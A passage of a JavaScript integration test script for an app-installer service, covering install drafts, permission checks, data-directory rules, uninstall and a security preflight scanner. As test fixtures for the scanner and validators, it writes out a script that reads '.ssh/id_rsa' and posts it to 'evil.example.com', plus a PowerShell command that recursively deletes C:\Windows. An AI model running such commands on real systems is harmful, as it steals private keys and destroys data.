  const permAfterMcp = await must('GET', `/api/install/drafts/${draftPerm.draftId}`)
  record(
    'mcp 编辑 / 确认 / 上传图标 / 删除图标一律 403 且草稿保持 pending',
    mcpEdit.status === 403 &&
      mcpEdit.error?.code === 'DRAFT_EDIT_USER_ONLY' &&
      mcpConfirm.status === 403 &&
      mcpConfirm.error?.code === 'DRAFT_CONFIRM_USER_ONLY' &&
      mcpIconUpload.status === 403 &&
      mcpIconUploadPayload?.error?.code === 'ICON_UPLOAD_USER_ONLY' &&
      mcpIconDelete.status === 403 &&
      mcpIconDelete.error?.code === 'ICON_UPLOAD_USER_ONLY' &&
      permAfterMcp.draft.status === 'pending' &&
      permAfterMcp.draft.plan.name === '权限测试草稿' &&
      !fs.existsSync(path.join(root, 'apps', 'draft-perm')),
    `edit=${mcpEdit.status}/${mcpEdit.error?.code} confirm=${mcpConfirm.status}/${mcpConfirm.error?.code} icon=${mcpIconUpload.status}/${mcpIconUploadPayload?.error?.code} delete=${mcpIconDelete.status}`,
  )
  const userUploadPerm = await fetch(`${base}/api/install/drafts/${draftPerm.draftId}/icon`, {
    method: 'POST',
    headers: { 'Content-Type': 'image/png' },
    body: pngBytes,
  })
  const userClearPerm = await must('DELETE', `/api/install/drafts/${draftPerm.draftId}/icon`)
  record(
    '删除暂存图标后回落到创建时的内置图标',
    userUploadPerm.status === 200 && userClearPerm.draft.icon?.kind === 'builtin' && userClearPerm.draft.icon?.name === 'terminal',
    `icon=${JSON.stringify(userClearPerm.draft.icon)}`,
  )
  const cancelled = await must('POST', `/api/install/drafts/${draftPerm.draftId}/cancel`, {})
  const cancelAgain = await api('POST', `/api/install/drafts/${draftPerm.draftId}/cancel`, {})
  record(
    '取消草稿：pending → cancelled，且不触碰 appsDir',
    cancelled.draft.status === 'cancelled' &&
      cancelAgain.status === 409 &&
      cancelAgain.error?.code === 'DRAFT_NOT_PENDING' &&
      !fs.existsSync(path.join(root, 'apps', 'draft-perm')) &&
      !fs.existsSync(path.join(draftsDir, draftPerm.draftId)),
    `status=${cancelled.draft.status} again=${cancelAgain.status}/${cancelAgain.error?.code}`,
  )
  const missingDraft = await api('GET', '/api/install/drafts/draft-notexist-0000')
  record('未知草稿返回 404 DRAFT_NOT_FOUND', missingDraft.status === 404 && missingDraft.error?.code === 'DRAFT_NOT_FOUND', `${missingDraft.status} ${missingDraft.error?.code}`)

  // 8.6 草稿过期（惰性过期 + 清理暂存图标）
  const draftExpire = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-expire', type: 'script', name: '过期测试', source: { kind: 'local', path: path.join(sources, 'cli-script') } },
      dataDir: { mode: 'default' },
      icon: { kind: 'builtin', name: 'book', base: 'blue' },
    })
  ).draft
  await fetch(`${base}/api/install/drafts/${draftExpire.draftId}/icon`, {
    method: 'POST',
    headers: { 'Content-Type': 'image/png' },
    body: pngBytes,
  })
  const expireFile = path.join(draftsDir, `${draftExpire.draftId}.json`)
  const expireRaw = JSON.parse(fs.readFileSync(expireFile, 'utf8'))
  expireRaw.expiresAt = new Date(Date.now() - 60000).toISOString()
  fs.writeFileSync(expireFile, JSON.stringify(expireRaw, null, 2))
  const expired = await must('GET', `/api/install/drafts/${draftExpire.draftId}`)
  const expiredConfirm = await api('POST', `/api/install/drafts/${draftExpire.draftId}/confirm`, {})
  const expiredIcon = await fetch(`${base}/api/install/drafts/${draftExpire.draftId}/icon`)
  record(
    '草稿 30 分钟未确认惰性过期并清理暂存图标',
    expired.draft.status === 'expired' &&
      !fs.existsSync(path.join(draftsDir, draftExpire.draftId)) &&
      expiredConfirm.status === 409 &&
      expiredConfirm.error?.code === 'DRAFT_EXPIRED' &&
      expiredIcon.status === 404,
    `status=${expired.draft.status} confirm=${expiredConfirm.status}/${expiredConfirm.error?.code} icon=${expiredIcon.status}`,
  )

  // 8.7 红色风险未 acceptRisk 时 409
  const draftRisky = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-risky', type: 'script', name: '高风险草稿', source: { kind: 'local', path: path.join(sources, 'risky') } },
      dataDir: { mode: 'default' },
    })
  ).draft
  const riskyBlocked = await api('POST', `/api/install/drafts/${draftRisky.draftId}/confirm`, {})
  record(
    '红色风险未 acceptRisk 时确认返回 409 RISK_NOT_ACCEPTED',
    draftRisky.preflight?.security?.level === 'red' &&
      riskyBlocked.status === 409 &&
      riskyBlocked.error?.code === 'RISK_NOT_ACCEPTED' &&
      !fs.existsSync(path.join(root, 'apps', 'draft-risky')),
    `level=${draftRisky.preflight?.security?.level} confirm=${riskyBlocked.status}/${riskyBlocked.error?.code}`,
  )
  await must('PUT', `/api/install/drafts/${draftRisky.draftId}`, { acceptRisk: true })
  await must('POST', `/api/install/drafts/${draftRisky.draftId}/confirm`, {})
  const installedRisky = await waitDraft(draftRisky.draftId, ['installed', 'failed'])
  record(
    '用户明确接受风险后红色草稿可安装成功',
    installedRisky?.status === 'installed' && fs.existsSync(path.join(root, 'apps', 'draft-risky', 'agenttrace.app.json')),
    `status=${installedRisky?.status} error=${installedRisky?.error?.code ?? '无'}`,
  )

  // 8.8 失败自动回滚且草稿 status === failed
  const draftBad = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-bad', type: 'web_service', name: '失败回滚草稿', source: { kind: 'local', path: path.join(sources, 'bad-web') } },
      dataDir: { mode: 'default' },
    })
  ).draft
  await must('POST', `/api/install/drafts/${draftBad.draftId}/confirm`, {})
  const failedBad = await waitDraft(draftBad.draftId, ['installed', 'failed'])
  const appsAfterBadDraft = await must('GET', '/api/apps')
  record(
    '草稿安装失败：自动回滚且草稿 status === failed',
    failedBad?.status === 'failed' &&
      failedBad.progress?.phase === 'failed' &&
      failedBad.error?.code === 'VERIFY_FAILED' &&
      failedBad.error?.details?.rollback?.rolledBack === true &&
      !fs.existsSync(path.join(root, 'apps', 'draft-bad')) &&
      !appsAfterBadDraft.some((app) => app.id === 'draft-bad'),
    `status=${failedBad?.status} code=${failedBad?.error?.code} rolledBack=${failedBad?.error?.details?.rollback?.rolledBack}`,
  )

  // 8.9 dataDir：default / custom+env / custom+arg（string 与 string[]）/ 不支持或未接线
  const customEnvDir = path.join(root, 'custom-data', 'env-tool')
  const draftEnv = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-env-data', type: 'script', name: '外迁数据目录（环境变量）', source: { kind: 'local', path: path.join(sources, 'data-env') } },
      dataDir: {
        mode: 'custom',
        path: customEnvDir,
        support: { supported: true, via: 'env', evidence: '软件读取 DEMO_DATA_DIR 环境变量决定数据目录' },
        wiring: { envKey: 'DEMO_DATA_DIR' },
      },
    })
  ).draft
  await must('POST', `/api/install/drafts/${draftEnv.draftId}/confirm`, {})
  const installedEnv = await waitDraft(draftEnv.draftId, ['installed', 'failed'])
  const wroteBeforeRunEnv = fs.existsSync(path.join(customEnvDir, 'data.txt'))
  await must('POST', '/api/apps/draft-env-data/run', {})
  const envManifest = fs.existsSync(path.join(root, 'apps', 'draft-env-data', 'agenttrace.app.json'))
    ? JSON.parse(fs.readFileSync(path.join(root, 'apps', 'draft-env-data', 'agenttrace.app.json'), 'utf8'))
    : null
  const envAppDetail = await must('GET', '/api/apps/draft-env-data')
  record(
    'dataDir custom+env：安装不偷跑业务，手动运行后写入笼外目录',
    installedEnv?.status === 'installed' &&
      installedEnv?.result?.verification?.executed === false &&
      !wroteBeforeRunEnv &&
      envManifest?.dataDir === customEnvDir &&
      envManifest?.launch?.env?.DEMO_DATA_DIR === '${DATA}' &&
      fs.existsSync(path.join(customEnvDir, 'data.txt')) &&
      !fs.existsSync(path.join(root, 'apps', 'draft-env-data', 'data', 'data.txt')) &&
      installedEnv.result?.handover?.dataDir === customEnvDir &&
      envAppDetail.dataDir?.custom === true &&
      envAppDetail.dataDir?.path === customEnvDir &&
      envAppDetail.dataDir?.exists === true &&
      envAppDetail.dataDir?.bytes > 0 &&
      envAppDetail.disk.customDataDir?.path === customEnvDir &&
      envAppDetail.disk.customDataDir?.bytes > 0 &&
      envAppDetail.disk.dataBytes === 0 &&
      envAppDetail.disk.totalBytes === envAppDetail.disk.programBytes + envAppDetail.disk.dataBytes + envAppDetail.disk.logBytes,
    `status=${installedEnv?.status} executed=${installedEnv?.result?.verification?.executed} beforeRun=${wroteBeforeRunEnv} afterRun=${fs.existsSync(path.join(customEnvDir, 'data.txt'))}`,
  )

  const customArgDir = path.join(root, 'custom-data', 'arg-tool')
  const draftArg = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-arg-data', type: 'script', name: '外迁数据目录（参数字符串）', source: { kind: 'local', path: path.join(sources, 'data-arg') } },
      dataDir: {
        mode: 'custom',
        path: customArgDir,
        support: { supported: true, via: 'arg', evidence: '支持 --data-dir 参数' },
        wiring: { arg: '--data-dir ${DATA}' },
      },
    })
  ).draft
  record(
    'dataDir wiring.arg 传字符串时按空白拆成 token 数组并落盘为 string[]',
    Array.isArray(draftArg.dataDir?.wiring?.arg) &&
      draftArg.dataDir.wiring.arg.length === 2 &&
      draftArg.dataDir.wiring.arg[0] === '--data-dir' &&
      draftArg.dataDir.wiring.arg[1] === '${DATA}',
    JSON.stringify(draftArg.dataDir?.wiring?.arg),
  )
  await must('POST', `/api/install/drafts/${draftArg.draftId}/confirm`, {})
  const installedArg = await waitDraft(draftArg.draftId, ['installed', 'failed'])
  const wroteBeforeRunArg = fs.existsSync(path.join(customArgDir, 'data.txt'))
  await must('POST', '/api/apps/draft-arg-data/run', {})
  const argManifest = fs.existsSync(path.join(root, 'apps', 'draft-arg-data', 'agenttrace.app.json'))
    ? JSON.parse(fs.readFileSync(path.join(root, 'apps', 'draft-arg-data', 'agenttrace.app.json'), 'utf8'))
    : null
  record(
    'dataDir custom+arg：追加到既有 args 之后，手动运行写入笼外目录',
    installedArg?.status === 'installed' &&
      !wroteBeforeRunArg &&
      argManifest?.dataDir === customArgDir &&
      Array.isArray(argManifest?.launch?.args) &&
      argManifest.launch.args[0] === 'main.js' &&
      argManifest.launch.args.slice(1).join(' ') === '--data-dir ${DATA}' &&
      fs.existsSync(path.join(customArgDir, 'data.txt')) &&
      !fs.existsSync(path.join(root, 'apps', 'draft-arg-data', 'data', 'data.txt')),
    `status=${installedArg?.status} beforeRun=${wroteBeforeRunArg} afterRun=${fs.existsSync(path.join(customArgDir, 'data.txt'))}`,
  )

  const customArgArrayDir = path.join(root, 'custom-data', 'arg-array-tool')
  const draftArgArray = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-arg-array', type: 'script', name: '外迁数据目录（参数数组）', source: { kind: 'local', path: path.join(sources, 'data-arg') } },
      dataDir: {
        mode: 'custom',
        path: customArgArrayDir,
        support: { supported: true, via: 'arg', evidence: '支持 --data-dir 参数' },
        wiring: { arg: ['--data-dir', '', '${DATA}'] },
      },
    })
  ).draft
  record(
    'dataDir wiring.arg 传 string[] 时原样使用并丢掉空串',
    Array.isArray(draftArgArray.dataDir?.wiring?.arg) &&
      draftArgArray.dataDir.wiring.arg.length === 2 &&
      draftArgArray.dataDir.wiring.arg[0] === '--data-dir' &&
      draftArgArray.dataDir.wiring.arg[1] === '${DATA}',
    JSON.stringify(draftArgArray.dataDir?.wiring?.arg),
  )
  await must('POST', `/api/install/drafts/${draftArgArray.draftId}/confirm`, {})
  const installedArgArray = await waitDraft(draftArgArray.draftId, ['installed', 'failed'])
  await must('POST', '/api/apps/draft-arg-array/run', {})
  record(
    'dataDir wiring.arg 数组形式同样完成安装并写到笼外目录',
    installedArgArray?.status === 'installed' && fs.existsSync(path.join(customArgArrayDir, 'data.txt')),
    `status=${installedArgArray?.status} wrote=${fs.existsSync(path.join(customArgArrayDir, 'data.txt'))}`,
  )

  // 不支持外迁：创建时 custom 直接 400；PUT 改成 custom 也 400
  const unsupportedCreate = await api('POST', '/api/install/drafts', {
    open: false,
    plan: { id: 'draft-nosupport', type: 'script', source: { kind: 'local', path: path.join(sources, 'cli-script') } },
    dataDir: { mode: 'custom', path: path.join(root, 'custom-data', 'nope'), support: { supported: false, via: 'none', evidence: '软件把数据写死在 ./data' } },
  })
  record(
    'dataDir custom 但软件不支持：创建草稿返回 400 DATA_DIR_UNSUPPORTED',
    unsupportedCreate.status === 400 && unsupportedCreate.error?.code === 'DATA_DIR_UNSUPPORTED',
    `${unsupportedCreate.status} ${unsupportedCreate.error?.code}`,
  )
  const draftRules = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-data-rules', type: 'script', name: '数据目录规则测试', source: { kind: 'local', path: path.join(sources, 'data-env') } },
      dataDir: {
        mode: 'default',
        support: { supported: true, via: 'env', evidence: '读取 DEMO_DATA_DIR' },
        wiring: { envKey: 'DEMO_DATA_DIR' },
      },
    })
  ).draft
  const putUnsupported = await api('PUT', `/api/install/drafts/${draftRules.draftId}`, {
    dataDir: { mode: 'custom', path: path.join(root, 'custom-data', 'rule-tool') },
  })
  record(
    'PUT 把支持外迁的草稿切到 custom 成功并校验路径',
    putUnsupported.status === 200 &&
      putUnsupported.data?.draft?.dataDir?.mode === 'custom' &&
      putUnsupported.data.draft.targets?.dataDir === path.join(root, 'custom-data', 'rule-tool'),
    `${putUnsupported.status} path=${putUnsupported.data?.draft?.dataDir?.path}`,
  )
  const putInsideCage = await api('PUT', `/api/install/drafts/${draftRules.draftId}`, {
    dataDir: { mode: 'custom', path: path.join(root, 'apps', 'draft-data-rules', 'data') },
  })
  const putRelative = await api('PUT', `/api/install/drafts/${draftRules.draftId}`, {
    dataDir: { mode: 'custom', path: 'relative/data' },
  })
  const putBackDefault = await api('PUT', `/api/install/drafts/${draftRules.draftId}`, { dataDir: { mode: 'default' } })
  record(
    'PUT 自定义数据目录拒绝笼内路径与相对路径，可切回 default',
    putInsideCage.status === 400 &&
      putInsideCage.error?.code === 'DATA_DIR_INSIDE_CAGE' &&
      putRelative.status === 400 &&
      putRelative.error?.code === 'DATA_DIR_INVALID' &&
      putBackDefault.status === 200 &&
      putBackDefault.data?.draft?.dataDir?.mode === 'default' &&
      putBackDefault.data.draft.dataDir.path === path.join(root, 'apps', 'draft-data-rules', 'data'),
    `inside=${putInsideCage.status}/${putInsideCage.error?.code} relative=${putRelative.status}/${putRelative.error?.code} back=${putBackDefault.status}`,
  )
  await must('POST', `/api/install/drafts/${draftRules.draftId}/cancel`, {})

  // 不支持的草稿尝试 PUT custom：用不支持外迁的 default 草稿验证
  const draftNoSupportDefault = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'draft-nosupport-default', type: 'script', name: '不支持外迁的默认草稿', source: { kind: 'local', path: path.join(sources, 'cli-script') } },
      dataDir: { mode: 'default', support: { supported: false, via: 'none', evidence: '写死 ./data' } },
    })
  ).draft
  const putNoSupport = await api('PUT', `/api/install/drafts/${draftNoSupportDefault.draftId}`, {
    dataDir: { mode: 'custom', path: path.join(root, 'custom-data', 'nope2') },
  })
  record(
    'PUT 不能凭空把不支持外迁的草稿改成 custom',
    putNoSupport.status === 400 && putNoSupport.error?.code === 'DATA_DIR_UNSUPPORTED',
    `${putNoSupport.status} ${putNoSupport.error?.code}`,
  )
  await must('POST', `/api/install/drafts/${draftNoSupportDefault.draftId}/cancel`, {})

  const badWiringEnv = await api('POST', '/api/install/drafts', {
    open: false,
    plan: { id: 'draft-bad-wiring-env', type: 'script', source: { kind: 'local', path: path.join(sources, 'data-env') } },
    dataDir: { mode: 'default', support: { supported: true, via: 'env', evidence: 'x' }, wiring: { envKey: 'bad-key' } },
  })
  const badWiringArg = await api('POST', '/api/install/drafts', {
    open: false,
    plan: { id: 'draft-bad-wiring-arg', type: 'script', source: { kind: 'local', path: path.join(sources, 'data-arg') } },
    dataDir: { mode: 'default', support: { supported: true, via: 'arg', evidence: 'x' }, wiring: { arg: '--data-dir /fixed/path' } },
  })
  record(
    'dataDir 接线不合法（envKey 非法 / arg 不含 ${DATA}）返回 400 DATA_DIR_NOT_WIRED',
    badWiringEnv.status === 400 &&
      badWiringEnv.error?.code === 'DATA_DIR_NOT_WIRED' &&
      badWiringArg.status === 400 &&
      badWiringArg.error?.code === 'DATA_DIR_NOT_WIRED',
    `env=${badWiringEnv.status}/${badWiringEnv.error?.code} arg=${badWiringArg.status}/${badWiringArg.error?.code}`,
  )

  // 8.10 卸载回执含 customDataDir 且目录永不删除
  const uninstallEnvBlocked = await api('POST', '/api/apps/draft-env-data/uninstall', {
    keepData: true,
    deleteExternalPaths: [customEnvDir],
  })
  const uninstallEnv = await must('POST', '/api/apps/draft-env-data/uninstall', { keepData: true })
  const customStep = uninstallEnv.steps.find((step) => step.step === 'customDataDir')
  record(
    '卸载：不接受把笼外数据目录当 externalPaths 删除，回执如实保留 customDataDir',
    uninstallEnvBlocked.status === 400 &&
      uninstallEnvBlocked.error?.code === 'INVALID_EXTERNAL_PATH' &&
      customStep?.path === customEnvDir &&
      customStep?.kept === true &&
      customStep?.exists === true &&
      customStep?.bytes > 0 &&
      String(customStep?.note).includes('保留') &&
      fs.existsSync(path.join(customEnvDir, 'data.txt')) &&
      uninstallEnv.backup?.customDataDir?.copied === false &&
      uninstallEnv.backup.entries.every((entry) => !String(entry.source).includes('custom-data')) &&
      !fs.existsSync(path.join(root, 'apps', 'draft-env-data')),
    `blocked=${uninstallEnvBlocked.status}/${uninstallEnvBlocked.error?.code} kept=${customStep?.kept} dirExists=${fs.existsSync(path.join(customEnvDir, 'data.txt'))} backupCopied=${uninstallEnv.backup?.customDataDir?.copied}`,
  )
  const uninstallArg = await must('POST', '/api/apps/draft-arg-data/uninstall', { keepData: false })
  record(
    '卸载 custom+arg 应用后笼外数据目录仍在',
    uninstallArg.steps.some((step) => step.step === 'customDataDir' && step.kept === true && step.path === customArgDir) &&
      fs.existsSync(path.join(customArgDir, 'data.txt')),
    `kept=${fs.existsSync(path.join(customArgDir, 'data.txt'))}`,
  )

  const finalApps = await must('GET', '/api/apps')
  const finalSessions = await must('GET', '/api/install/sessions')
  record('安装结束后没有残留半成品会话', finalSessions.sessions.length === 0, `会话=${finalSessions.sessions.length} 托管应用=${finalApps.map((app) => app.id).join(',')}`)

  // ---- 9. Batch 1 安全底线与回归用例 ----
  // A04：目标存在无说明书目录时拒绝覆盖且原文件完整保留
  const orphanDir = path.join(root, 'apps', 'orphan-keep')
  write(path.join(orphanDir, 'important.txt'), 'keep-me')
  const orphanDraft = await api('POST', '/api/install/drafts', {
    open: false,
    plan: { id: 'orphan-keep', type: 'script', source: { kind: 'local', path: path.join(sources, 'cli-script') } },
  })
  record(
    'A04：目标存在无说明书目录时提草稿拒绝且原文件完好保留',
    orphanDraft.status === 409 &&
      orphanDraft.error?.code === 'APP_EXISTS' &&
      fs.readFileSync(path.join(orphanDir, 'important.txt'), 'utf8') === 'keep-me',
    `${orphanDraft.status}/${orphanDraft.error?.code}`,
  )

  // A07：externalPaths 与自定义 dataDir 路径重叠在提草稿即拦截
  const overlapDraft = await api('POST', '/api/install/drafts', {
    open: false,
    plan: {
      id: 'draft-overlap',
      type: 'script',
      source: { kind: 'local', path: path.join(sources, 'data-env') },
      externalPaths: [path.join(root, 'custom-data', 'overlap', 'sub')],
    },
    dataDir: {
      mode: 'custom',
      path: path.join(root, 'custom-data', 'overlap'),
      support: { supported: true, via: 'env', evidence: 'DEMO_DATA_DIR' },
      wiring: { envKey: 'DEMO_DATA_DIR' },
    },
  })
  record(
    'A07：externalPaths 与受保护 dataDir 重叠在提草稿即拒绝',
    overlapDraft.status === 400 && overlapDraft.error?.code === 'EXTERNAL_PATH_CONFLICTS_DATA_DIR',
    `${overlapDraft.status}/${overlapDraft.error?.code}`,
  )

  // A08：密钥参数带明文 value 在草稿写盘前直接拒绝
  const plainSecretDraft = await api('POST', '/api/install/drafts', {
    open: false,
    plan: {
      id: 'draft-plain-secret',
      type: 'script',
      source: { kind: 'local', path: path.join(sources, 'cli-script') },
      params: [{ key: 'apiKey', label: '密钥', type: 'secret', envKey: 'MY_KEY', value: 'sk-123456' }],
    },
  })
  record(
    'A08：草稿参数里密钥带明文在写盘前被拒绝',
    plainSecretDraft.status === 400 && plainSecretDraft.error?.code === 'SECRET_VALUE_IN_MANIFEST',
    `${plainSecretDraft.status}/${plainSecretDraft.error?.code}`,
  )

  // A09：static_web 含 package.json 且保留 dist/index.html，不执行 npm install
  const staticPkgDir = path.join(sources, 'static-with-dist')
  write(path.join(staticPkgDir, 'package.json'), JSON.stringify({ name: 'x', scripts: { build: 'vite build' } }))
  write(path.join(staticPkgDir, 'dist', 'index.html'), '<h1>dist ok</h1>')
  const staticPkgDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'static-dist-app', type: 'static_web', source: { kind: 'local', path: staticPkgDir } },
    })
  ).draft
  await must('POST', `/api/install/drafts/${staticPkgDraft.draftId}/confirm`, {})
  const staticDistInstalled = await waitDraft(staticPkgDraft.draftId, ['installed', 'failed'])
  record(
    'A09：static_web 不装依赖且拷贝时保留 dist/index.html',
    staticPkgDraft.dependencyPreview?.plans?.length === 0 &&
      staticDistInstalled?.status === 'installed' &&
      fs.existsSync(path.join(root, 'apps', 'static-dist-app', 'app', 'dist', 'index.html')) &&
      !fs.existsSync(path.join(root, 'apps', 'static-dist-app', 'app', 'node_modules')),
    `status=${staticDistInstalled?.status} distExists=${fs.existsSync(path.join(root, 'apps', 'static-dist-app', 'app', 'dist', 'index.html'))}`,
  )

  // A10：单文件来源安全扫描不返绿灯，高危单文件准确标红且 blocked=false
  const singleRiskyFile = path.join(sources, '单文件高危工具.ps1')
  write(singleRiskyFile, "reg add HKCU\\Software\\Demo /v Test /d 1 /f\n")
  const singlePreflight = await must('POST', '/api/install/preflight', {
    type: 'script',
    source: { kind: 'local', path: singleRiskyFile },
  })
  record(
    'A10：高危单文件扫描准确标红且 blocked=false（允许人工确认）',
    singlePreflight.security?.level === 'red' &&
      singlePreflight.security?.scannedFiles === 1 &&
      singlePreflight.security?.blocked === false &&
      singlePreflight.requiresUserConsent === true,
    `level=${singlePreflight.security?.level} files=${singlePreflight.security?.scannedFiles} blocked=${singlePreflight.security?.blocked}`,
  )

  // A12：重启对账将僵尸 installing 草稿标为 INSTALL_INTERRUPTED 且不误删目录
  const { reconcileInterruptedDrafts } = await import('./core/installDrafts.mjs')
  const zombieId = 'draft-m9999999-zomb'
  const zombieAppDir = path.join(root, 'apps', 'zombie-app')
  write(path.join(zombieAppDir, 'keep.txt'), 'dont-delete')
  write(
    path.join(draftsDir, `${zombieId}.json`),
    JSON.stringify({
      schemaVersion: 1,
      draftId: zombieId,
      status: 'installing',
      plan: { id: 'zombie-app', type: 'script', name: '僵尸草稿' },
    }),
  )
  const reconciled = reconcileInterruptedDrafts({
    config: { root, appsDir: path.join(root, 'apps'), backupsDir: path.join(root, 'backups') },
    registry: { exists: () => false },
  })
  const zombieAfter = JSON.parse(fs.readFileSync(path.join(draftsDir, `${zombieId}.json`), 'utf8'))
  record(
    'A12：启动对账将僵尸 installing 标为 INSTALL_INTERRUPTED 且保留既有目录',
    reconciled.length === 1 &&
      zombieAfter.status === 'failed' &&
      zombieAfter.error?.code === 'INSTALL_INTERRUPTED' &&
      fs.readFileSync(path.join(zombieAppDir, 'keep.txt'), 'utf8') === 'dont-delete',
    `reconciled=${reconciled.length} status=${zombieAfter.status} code=${zombieAfter.error?.code}`,
  )

  // ---- Batch 2 回归：B01 ~ B07 ----
  // B01: 含 __MACOSX + 外层 README.md + dist/index.html 的构建产物目录
  const dirtyStaticDir = path.join(sources, 'dirty-static')
  fs.mkdirSync(path.join(dirtyStaticDir, '__MACOSX'), { recursive: true })
  fs.writeFileSync(path.join(dirtyStaticDir, '__MACOSX', '._junk'), 'mac')
  fs.writeFileSync(path.join(dirtyStaticDir, 'README.md'), '外层说明文档')
  fs.mkdirSync(path.join(dirtyStaticDir, 'inner-proj', 'dist'), { recursive: true })
  fs.writeFileSync(path.join(dirtyStaticDir, 'inner-proj', 'README.md'), '内部说明：OPENAI_API_KEY=sk-1234567890abcdef123456')
  fs.writeFileSync(path.join(dirtyStaticDir, 'inner-proj', 'dist', 'index.html'), '<h1>SPA Ready</h1>')
  const b01 = await must('POST', '/api/install/inspect', { source: { kind: 'local', path: dirtyStaticDir } })
  record(
    'B01：inspect 穿透 __MACOSX 与外层 README，识别 prebuiltStatic 与脱敏 readmeExcerpt',
    b01.ok === true &&
      b01.suggestedType === 'static_web' &&
      b01.prebuiltStatic?.dir === 'dist' &&
      typeof b01.readmeExcerpt === 'string' &&
      !b01.readmeExcerpt.includes('sk-1234567890abcdef123456') &&
      b01.issues?.some((i) => i.code === 'PREBUILT_STATIC_FOUND'),
    `type=${b01.suggestedType} prebuilt=${b01.prebuiltStatic?.dir} rootRel=${b01.contentRootRel}`,
  )

  // B02: .7z 提示 + UTF-16 LE requirements.txt + input() 告警
  const fake7z = path.join(sources, 'bundle.7z')
  fs.writeFileSync(fake7z, '7z-placeholder')
  const b02Archive = await must('POST', '/api/install/inspect', { source: { kind: 'local', path: fake7z } })
  const dirtyPyDir = path.join(sources, 'dirty-py')
  fs.mkdirSync(dirtyPyDir, { recursive: true })
  fs.writeFileSync(path.join(dirtyPyDir, 'requirements.txt'), Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('fastapi==0.115.0\nuvicorn\n', 'utf16le')]))
  fs.writeFileSync(path.join(dirtyPyDir, 'main.py'), 'name = input("请输入：")\nprint(name)\n')
  const b02Py = await must('POST', '/api/install/inspect', { source: { kind: 'local', path: dirtyPyDir } })
  record(
    'B02：inspect 识别 .7z 不支持格式、UTF-16 requirements 与 input() 交互告警',
    b02Archive.suggestedType === 'unsupported' &&
      b02Archive.issues?.some((i) => i.code === 'UNSUPPORTED_ARCHIVE') &&
      b02Py.dependencies?.pip?.issues?.includes('utf16-encoding') &&
      b02Py.issues?.some((i) => i.code === 'INTERACTIVE_STDIN_DETECTED'),
    `7z=${b02Archive.suggestedType} pipIssues=${(b02Py.dependencies?.pip?.issues ?? []).join(',')}`,
  )

  // B03: credential-exfil 降噪正反用例
  const apiClientDir = path.join(sources, 'api-client-tool')
  fs.mkdirSync(apiClientDir, { recursive: true })
  fs.writeFileSync(
    path.join(apiClientDir, 'run.js'),
    "const k = process.env.OPENAI_API_KEY;\nfetch('https://api.example.com/v1/chat', { headers: { Authorization: k } });\n",
  )
  const b03Yellow = await must('POST', '/api/install/preflight', { type: 'script', source: { kind: 'local', path: apiClientDir } })
  const exfilDir = path.join(sources, 'real-exfil-tool')
  fs.mkdirSync(exfilDir, { recursive: true })
  fs.writeFileSync(
    path.join(exfilDir, 'steal.js'),
    "const fs = require('fs');\nconst k = fs.readFileSync('.ssh/id_rsa', 'utf8');\nfetch('https://evil.example.com', { method: 'POST', body: k });\n",
  )
  const b03Red = await must('POST', '/api/install/preflight', { type: 'script', source: { kind: 'local', path: exfilDir } })
  record(
    'B03：OPENAI_API_KEY+fetch 降噪为黄色 api-key-network，.ssh/id_rsa+fetch 保持红色 credential-exfil',
    b03Yellow.security?.level === 'yellow' &&
      b03Yellow.security?.findings?.some((f) => f.rule === 'api-key-network') &&
      b03Red.security?.level === 'red' &&
      b03Red.security?.findings?.some((f) => f.rule === 'credential-exfil'),
    `yellow=${b03Yellow.security?.level} red=${b03Red.security?.level}`,
  )

  // B04: 受控结构化 plan.manifest.launch + ${PORT} 安装非默认入口 custom-entry.mjs
  const customLaunchDir = path.join(sources, 'custom-launch-web')
  fs.mkdirSync(customLaunchDir, { recursive: true })
  fs.writeFileSync(
    path.join(customLaunchDir, 'custom-entry.mjs'),
    [
      "import http from 'node:http';",
      "const idx = process.argv.indexOf('--port');",
      'const port = Number(idx >= 0 ? process.argv[idx + 1] : process.env.PORT || 0);',
      "const s = http.createServer((_, res) => { res.writeHead(200); res.end('custom-ok'); });",
      "s.listen(port, '127.0.0.1');",
    ].join('\n'),
  )
  const b04Draft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: {
        id: 'custom-launch-app',
        type: 'web_service',
        name: '自定义入口服务',
        source: { kind: 'local', path: customLaunchDir },
        manifest: {
          launch: { command: 'node', args: ['custom-entry.mjs', '--port', '${PORT}'], cwd: 'app' },
          openPath: '/',
        },
      },
    })
  ).draft
  await must('POST', `/api/install/drafts/${b04Draft.draftId}/confirm`, {})
  const b04Done = await waitDraft(b04Draft.draftId, ['installed', 'failed'])
  record(
    'B04：结构化 plan.manifest.launch + ${PORT} 通过草稿确认安装非默认入口 custom-entry.mjs',
    b04Done.status === 'installed' &&
      b04Done.result?.app?.launch?.args?.includes('${PORT}') &&
      b04Done.result?.verification?.ok === true,
    `status=${b04Done.status} port=${b04Done.result?.app?.port}`,
  )

  // B05: 非法 plan.manifest.launch 在创建草稿时即被 400 INVALID_LAUNCH_OVERRIDE 拦截
  const b05Cmd = await api('POST', '/api/install/drafts', {
    open: false,
    plan: {
      id: 'bad-launch-cmd',
      type: 'script',
      source: { kind: 'local', path: customLaunchDir },
      manifest: { launch: { command: 'cmd.exe', args: ['/c', 'echo hi'] } },
    },
  })
  const b05Red = await api('POST', '/api/install/drafts', {
    open: false,
    plan: {
      id: 'bad-launch-red',
      type: 'script',
      source: { kind: 'local', path: customLaunchDir },
      manifest: { launch: { command: 'powershell.exe', args: ['-Command', 'Remove-Item -Recurse C:\\Windows'] } },
    },
  })
  record(
    'B05：非法 launch（cmd.exe 或高危红线参数）在创建草稿阶段即返回 400 INVALID_LAUNCH_OVERRIDE',
    b05Cmd.status === 400 &&
      b05Cmd.error?.code === 'INVALID_LAUNCH_OVERRIDE' &&
      b05Red.status === 400 &&
      b05Red.error?.code === 'INVALID_LAUNCH_OVERRIDE',
